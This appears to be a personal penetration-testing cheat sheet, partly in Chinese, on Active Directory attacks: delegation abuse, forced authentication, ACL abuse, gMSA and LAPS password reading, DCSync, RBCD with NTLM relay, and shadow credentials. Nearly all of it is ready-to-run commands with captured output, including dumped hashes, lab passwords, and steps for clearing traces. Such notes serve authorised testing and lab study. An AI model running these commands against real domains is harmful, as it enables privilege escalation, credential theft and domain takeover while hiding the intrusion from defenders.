# References 
https://bloodhound.specterops.io/resources/edges/overview  
It's worth familiarizing yourself with all of the BloodHound edges and as many Active Directory Extended Rights as possible as you never know when you may encounter a less common one during an assessment.  
# Delegation Attacks
>The essence of delegation abuse: The delegation mechanism allows “an account to access another service on behalf of any user.” If you control this “trusted for delegation” account, you can use it to impersonate a domain administrator and access the target. This is equivalent to holding a power of attorney that allows you to sign on behalf of anyone at will.
### Unconstrained Delegation Attack
>原理一句话：配置了非约束委派的机器（比如 WEB01），任何用户只要向它认证过，它的内存里就缓存了该用户的 TGT。如果你控制了这台机器，并且能诱骗一台高权机器（比如域控）向它认证，你就能抓到域控的 TGT。
```
# ===== 第一步：找非约束委派机器 =====
Powerview.ps1
Get-DomainComputer -Unconstrained | select dnshostname, useraccountcontrol
Get-NetComputer -Unconstrained

# ===== 第二步：在已控的非约束机器上启动票据监控（需要 SYSTEM）=====
.\Rubeus.exe monitor /interval:5 /filteruser:DC01$ /nowrap
# /interval:5     每 5 秒轮询一次 LSASS
# /filteruser     只看域控机器账户的票
# /nowrap         单行输出，方便复制

# ===== 第三步：强制域控向你的机器认证（Printerbug）=====
# 在攻击机（Linux）上：
python3 printerbug.py corp.local/lowpriv:Password123@10.10.10.1 WEB01.corp.local
# 含义：让 10.10.10.1（域控）去认证 WEB01.corp.local（你控制的非约束机器）

# ===== 域控关了 Print Spooler？用备选方案 =====
# PetitPotam（MS-EFSRPC）
python3 PetitPotam.py -u lowpriv -p Password123 -d corp.local WEB01.corp.local 10.10.10.1

# DFSCoerce（MS-DFSNM，域控上 DFS 服务常驻）
python3 dfscoerce.py -u lowpriv -p Password123 -d corp.local WEB01.corp.local 10.10.10.1

# 统一工具 Coercer（自动枚举所有可用强制认证手段）
coercer coerce -u lowpriv -p Password123 -d corp.local -t 10.10.10.1 -l WEB01.corp.local

# ===== 第四步：捕获域控 TGT 后，注入并用它 DCSync =====
.\Rubeus.exe ptt /ticket:doIFuj...base64...

# 用域控机器账户的票去做 DCSync
# （Linux 侧把 base64 转成 ccache 后）
python3 secretsdump.py -k -no-pass corp.local/'DC01$'@dc01.corp.local -just-dc-user krbtgt
```
### Constrained Delegation Attacks
>原理一句话：某账户（比如 SVC_WEB）被配置了 msDS-AllowedToDelegateTo，允许它代表用户访问指定服务。如果你拿到了这个账户的密码或哈希，就能用 S4U2Self + S4U2Proxy 协议，冒充任意用户（含域管）去访问那个服务。
```
# ===== 第一步：找约束委派账户 =====
Get-DomainUser -TrustedToAuth | select samaccountname, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth
# 或直接 LDAP 查：msDS-AllowedToDelegateTo 非空的

# ===== 第二步：用 getST.py 请求冒充票据（Impacket）=====
# 已知 SVC_WEB 的密码：
python3 getST.py -spn cifs(http|host)/dc01.corp.local -impersonate Administrator \
  -dc-ip 10.10.10.1 corp.local/svc_web:Password123

# 已知 SVC_WEB 的哈希：
python3 getST.py -spn cifs(http|host)/dc01.corp.local -impersonate Administrator \
  -dc-ip 10.10.10.1 -hashes :<NTLM哈希> corp.local/svc_web

# 输出的 ccache 会像这样：Administrator@cifs_dc01.corp.local@CORP.LOCAL.ccache

export KRB5CCNAME=Administrator@cifs_dc01.corp.local@CORP.LOCAL.ccache
python3 secretsdump.py -k -no-pass corp.local/Administrator@dc01.corp.local

# ===== Rubeus 方式（Windows 侧，一条命令完成）=====
.\Rubeus.exe s4u /user:svc_web /rc4:<哈希> /impersonateuser:Administrator \
  /msdsspn:cifs/dc01.corp.local /ptt
```

# ACL Abuse
### Enumeration ACL
enumerated objects that the user wley has control over
```powershell
Import-Module .\PowerView.ps1

$sid = Convert-NameToSid wley or Get-DomainUser -Identity adunn  |select samaccountname,objectsid,memberof,useraccountcontrol |fl

Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}
```
ACL permissions wley has over group "GPO Management"
```powershell
Get-DomainObjectAcl -ResolveGUIDs -Identity "GPO Management" | ? {$_.SecurityIdentifier -eq $sid}
```
### ACE 
**ForceChangePassword** - Change Password.    +

**GenericAll** - Over User/Group Change Password/add to group.

**AddKeyCredentialLink** - Shadow Credentials Attack.

**GenericWrite** - Shadow Credentials Attack.    

**AddMember** - Add self into privileged group.

**WriteDACL** - DACL chain, add Generic All.

**WriteOwner** - DACL chain, add Generic All.


```powershell
powershell -ep bypass
Import-module .\PowerView.ps1

Find SIDs which has GenericAll Permission on "Management Department" Group:
Get-ObjectAcl -Identity "Management Department" | ? {$_.ActiveDirectoryRights -eq "GenericAll"} | select SecurityIdentifier,ActiveDirectoryRights

Find interesting domain object permissions whose permissions are GenericAll:
Find-InterestingDomainAcl | ? {$_.ActiveDirectoryRights -eq "GenericAll"}

Conver SIDs to UserAccount names:
"S-1-5-21-1987370270-658905905-1781884369-512","S-1-5-21-1987370270-658905905-1781884369-1104","S-1-5-32-548","S-1-5-18","S-1-5-21-1987370270-658905905-1781884369-519" | Convert-SidToName
Convert-SidToName S-1-5-21-1987370270-658905905-1781884369-553
```
When Stephanie has GenericAll permissions on "Management Department" group, you can add her to Management Department group
```
net group "Management Department" stephanie /add /domain
```

### Linux Abuse of Over large Permission Over Group and Object
Add the user to the target group
```
net rpc group addmem "TargetGroup" "TargetUser" -U "DOMAIN"/"ControlledUser"%"Password" -S "DomainController"
bloodyad --host ip -d domain -u attacker -p pwd add groupMember "Domain Admins" attacker
```
Change Password
```
net rpc password "TargetUser" "test@password123" -U "sequel.htb"/"ControlledUser"%"WqSZAF6CysDQbGb3" -S "10.10.11.51"
bloodyad --host ip -d domain -u username -p pwd set password victim 'NewPassw0rd!'
```
### Abusing WriteOwner over User
```
sudo timedatectl set-ntp off                                                                                          
sudo rdate -n 10.10.11.51 
python3 owneredit.py -action write -new-owner 'ControlledUser' -target 'TargetUser' 'domain'/'ControlledUser':'WqSZAF6CysDQbGb3'

python3 dacledit.py -action 'write' -rights 'FullControl' -principal 'ControlledUser' -target 'TargetUser' 'domain'/'ControlledUser':'WqSZAF6CysDQbGb3'

net rpc password "TargetUser" "test@password123" -U "sequel.htb"/"ControlledUser"%"WqSZAF6CysDQbGb3" -S "10.10.11.51"
```
### Abusing WriteDACL
```
bloodyad --host ip -d domain -u controlled_user -p pwd add genericAll victim controlled_user
```
### Abuse read right over a Group Managed Service Account (gMSA)
```
Get-ADServiceAccount -Filter * | where-object {$_.ObjectClass -eq "msDS-GroupManagedServiceAccount"}
Get-ADServiceAccount -Filter {name -eq 'svc_apache'} -Properties * | Select CN,DNSHostName,DistinguishedName,MemberOf,Created,LastLogonDate,PasswordLastSet,msDS-ManagedPasswordInterval,PrincipalsAllowedToDelegateToAccount,PrincipalsAllowedToRetrieveManagedPassword,ServicePrincipalNames
.\GMSAPasswordReader.exe --accountname=SVC_APACHE

[*] Input username             : svc_apache$
[*] Input domain               : HEIST.OFFSEC
[*] Salt                       : HEIST.OFFSECsvc_apache$
[*]       rc4_hmac             : 83AC7FECFBF44780E3AAF5D04DD368A5
[*]       aes128_cts_hmac_sha1 : 08E643C43F775FAC782EDBB04DD40541
[*]       aes256_cts_hmac_sha1 : 588C2BB865E771ECAADCB48ECCF4BCBCD421BF329B0133A213C83086F1A2E3D7
[*]       des_cbc_md5          : 9E340723700454E9

Calculating hashes for Current Value
[*] Input username             : svc_apache$
[*] Input domain               : HEIST.OFFSEC
[*] Salt                       : HEIST.OFFSECsvc_apache$
[*]       rc4_hmac             : 0AFF0D9DFA8B436E6688697B0A47B50C (NTLM Hash)
[*]       aes128_cts_hmac_sha1 : C958BEE96DEE78F9035F460B91EC6D86
[*]       aes256_cts_hmac_sha1 : D3C18DAF21128CAFEAECE5BFF6599A0A4DFB2E9BE22F6CFE13677688B0A34988
[*]       des_cbc_md5          : 0804169DCECB6102
```
### Abusing ReadLaps Password
>LAPS allows you to manage the local Administrator password (which is randomized, unique, and changed regularly) on domain-joined computers. These passwords are centrally stored in Active Directory and restricted to authorized users using ACLs. 
```
lapsdumper -u fmcsorley -p CrabSharkJellyfish192 -d hutch.offsec -l 192.168.153.122
lapsdumper -u user -p e52cac67419a9a224a3b108f3fa6cb6d:8846f7eaee8fb117ad06bdd830b7586c -d domain.local -l dc host
ldapsearch -v -c -D fmcsorley@hutch.offsec -w CrabSharkJellyfish192 -b "DC=hutch,DC=offsec" -H ldap://192.168.153.122 "(ms-MCS-AdmPwd=*)" ms-MCS-AdmPwd
```
### Domain Controller Synchronization
Required:   
Replicating Directory Changes    
Replicating Directory Changes All  
By default, Domain admins, enterprise admins, administrators, DC Computer Accounts have above permissions.  
Furthermore, if there is ACL assigned above permissions to low-privileged user, dcsync can still be performed.
```
lsadump::dcsync /domain:domain /user:<user>
kali: impacket-secretsdump -just-dc corp.com/controlledUser:"BrouhahaTungPerorateBroom2023\!"@192.168.50.70
impacket-secretsdump celia.almeda:7k8XHk3dMtmpnC7@10.10.96.142 -sam SAM -system SYSTEM -outputfile /home/kali/Desktop/admin_hash.txt
impacket-secretsdump celia.almeda@10.10.96.142 -sam SAM -system SYSTEM -outputfile /home/kali/Desktop/admin_hash.txt -hashes lm:nt

NTDS.DIT Secrets and Kerberos Key:
impacket-secretsdump 'htb.local'/'venom':'newP@ssword2022'@10.10.10.161
```
Powerview.ps1 to check for Reversible Encryption Option
```
Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontro
```
# Resource Based Constrained Delegation Attack (RBCD)
>GenericAll, GenericWrite, WriteDacl, WriteOwner, Owns, WriteAccountRestrictions, or AddAllowedToAct from controlled user onto computer objects  
>所有 RBCD 攻击的共同基石：你拥有对目标计算机对象 msDS-AllowedToActOnBehalfOfOtherIdentity 属性的写权限，GenericWrite、GenericAll、WriteDACL 或 WriteProperty

Check ms-DS-MachineAccountQuota
```
nxc ldap ip -u -p -M maq
ldapsearch -x -H ldap://<DC_IP> \
  -D 'user@corp.local' -W \
  -b 'DC=corp,DC=local' -s base \
  '(objectClass=*)' ms-DS-MachineAccountQuota
```
Check msDS-AllowedToActOnBehalfOfOtherIdentity among all objects in corp.local domain
```
ldapsearch -x -H ldap://<DC_IP> \
  -D 'user@corp.local' -W \
  -b 'DC=corp,DC=local' -s sub \
  '(msDS-AllowedToActOnBehalfOfOtherIdentity=*)' \
  distinguishedName objectClass sAMAccountName msDS-AllowedToActOnBehalfOfOtherIdentity
```
Detection:
```
Get-DomainComputer | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier.value) -Force; $_} | Where-Object { $_.ActiveDirectoryRights -like '*GenericWrite*' }
Get-DomainComputer | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier.value) -Force; $_} | Where-Object { $_.ActiveDirectoryRights -like '*GenericAll*' }

Output:
AceType               : AccessAllowed
ObjectDN(to)          : CN=RESOURCEDC,OU=Domain Controllers,DC=resourced,DC=local
ActiveDirectoryRights : GenericAll
OpaqueLength          : 0
ObjectSID             : S-1-5-21-537427935-490066102-1511301751-1000
InheritanceFlags      : ContainerInherit
BinaryLength          : 36
IsInherited           : False
IsCallback            : False
PropagationFlags      : None
SecurityIdentifier    : S-1-5-21-537427935-490066102-1511301751-1105
AccessMask            : 983551
AuditFlags            : None
AceFlags              : ContainerInherit
AceQualifier          : AccessAllowed
Identity(from)        : resourced\L.Livingstone
```
Bloodhound showing GenericAll privileges on the Domain Controller  
![image](https://github.com/user-attachments/assets/8a75dfbe-58a3-44a6-a962-dd34daf4b465)
Create a machine account we control
```
impacket-addcomputer -computer-name 'evilpc$' -computer-pass 'h4x' resourced.local/vingstone -hashes :942f15864b02fdee9f742616ea1eb778
```
Write RBCD attribute over target,let target trust evilpc$
```
python3 rbcd.py -action write -delegate-to "target$" -delegate-from "evilpc$" -dc-ip dc_ip resourced.local/vingstone:pwd
-delegate-from machine account we control
-delegate-to 目标机器账号(要攻击的机器)
```
Use S4U impersonate admin, take TGT
```
impacket-getST -spn cifs/target.resourced.local -impersonate administrator 'resouced.local/evilpc$:h4x' -dc-ip dc_ip
export KRB5CCNAME = path_to_Administrator@cifs_resourcedc.resourced.local@RESOURCED.LOCAL.ccache
impacket-psexec administrator@target.corp.com -k -no-pass
```
For clearing traces:
```
rbcd.py -action remove 
```
![image](https://github.com/user-attachments/assets/dbf59a75-11c3-4517-b0e7-60f5894aba5b)

### NTLMRelay + RBCD
Prerequisites:  
1. nxc ldap DC_IP -u user -p pass -M ldap-checker 输出显示 signing/EPA NOT enforced 才可中继  
2. nxc ldap DC_IP -u user -p pass -M maq 大于 0 可自动建号；等于 0 需准备已控机器账户, --escalate-user '<已控账户$>' + --no-add-computer   
```
#Step one: 在攻击机上运行 ntlmrelayx.py，开启 --delegate-access 参数，让它在中继成功后自动配置 RBCD。
sudo impacket-ntlmrelayx.py -t ldaps://<DC_IP> --delegate-access --remove-mic -smb2support

Step two:使用 Coercer 或 PetitPotam 等工具，利用 MS-EFSRPC、PrinterBug 等协议，强迫目标机器向你的 IP 发起认证。
python3 Coercer.py coerce -l <YOUR_IP> -t <TARGET_IP> -u <user> -p <pass> -d <domain> --always-continue
target_ip - 是被“强迫”发起认证的那台机器，也就是你希望最终通过 RBCD 接管的主机,最好不是dc_ip

Step three:
Adding new computer with username: RANDOM$ ...
Delegation rights modified successfully!
RANDOM$ can now impersonate users on TARGET$ via S4U2Proxy

Step four:使用上一步生成的机器账户和密码，通过 getST.py 请求一张以管理员身份访问目标机器 CIFS 服务的票据。
getST.py -spn 'cifs/TARGET.domain.com' -impersonate Administrator \
  -dc-ip <DC_IP> 'domain/RANDOM$:<relay_generated_password>'

Step five:
export KRB5CCNAME = path_to_ccache_file
impacket-psexec administrator@target.corp.com -k -no-pass
secretsdump.py -k -no-pass
```
# Shadow Credential Attack
Prerequsites:  
1. GenericWrite or AddKeyCredentialLink permission over target
2. DC meedts Windows Server 2016+  
3. ADCS existed
```
python3 pywhisker.py -d "certified.htb" -u "judith.mader" -p "judith09" --target "management_svc" --action "add"
[*] Searching for the target account
[*] Target user found: CN=management service,CN=Users,DC=certified,DC=htb
[*] Generating certificate
[*] Certificate generated
[*] Generating KeyCredential
[*] KeyCredential generated with DeviceID: 05521294-1c22-cd5e-9836-5d22c2074ba7
[*] Updating the msDS-KeyCredentialLink attribute of management_svc
[+] Updated the msDS-KeyCredentialLink attribute of the target object
[+] Saved PFX (#PKCS12) certificate & key at path: g17jPEmM.pfx
[*] Must be used with password: TBwxEdb3kfdFrnTrYLb7
[*] A TGT can now be obtained with https://github.com/dirkjanm/PKINITtools

python gettgtpkinit.py -cert-pfx t0cZeyin.pfx -pfx-pass Ryk4iT9K3g7uEgqSfFG1 certified.htb/management_svc management_svc.ccache
2025-02-05 10:13:39,724 minikerberos INFO     Loading certificate and key from file
INFO:minikerberos:Loading certificate and key from file
2025-02-05 10:13:39,732 minikerberos INFO     Requesting TGT
INFO:minikerberos:Requesting TGT


2025-02-05 10:14:36,995 minikerberos INFO     AS-REP encryption key (you might need this later):
INFO:minikerberos:AS-REP encryption key (you might need this later):
2025-02-05 10:14:36,996 minikerberos INFO     1dde55cc8c3ee35511712e96382fd98c8b8c096506601a57901a9e3949763db6
INFO:minikerberos:1dde55cc8c3ee35511712e96382fd98c8b8c096506601a57901a9e3949763db6
2025-02-05 10:14:36,997 minikerberos INFO     Saved TGT to file
INFO:minikerberos:Saved TGT to file

export KRB5CCNAME=management_svc.ccache
└─$ python3 ./PKINITtools/getnthash.py -key 1dde55cc8c3ee35511712e96382fd98c8b8c096506601a57901a9e3949763db6 certified.htb/management_svc
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Using TGT from cache
[*] Requesting ticket to self with PAC
Recovered NT Hash
a091c1832bcdd4677c28b5a6a1295584

Clear Traces:
python3 pywhisker.py -d corp.local -u attacker -p 'Password123' --target victim \
  --action remove --device-id <刚才的DeviceID>
```
Second Way:
```
certipy shadow auto -u attacker@corp.local -p 'Password123' -dc-ip 10.10.10.1 -account victim
certipy shadow auto -u attacker@corp.local -p 'Password123' -dc-ip 10.10.10.1 -account 'WS01$' (for machine account)
```
Third Way on windows:
```
.\Whisker.exe list /target:victim /domain:corp.local /dc:dc01.corp.local
.\Whisker.exe add /target:victim /domain:corp.local /dc:dc01.corp.local /path:cert.pfx /password:Passw0rd1
.\Whisker.exe remove /target:victim /domain:corp.local /dc:dc01.corp.local /deviceid:<ID>
```
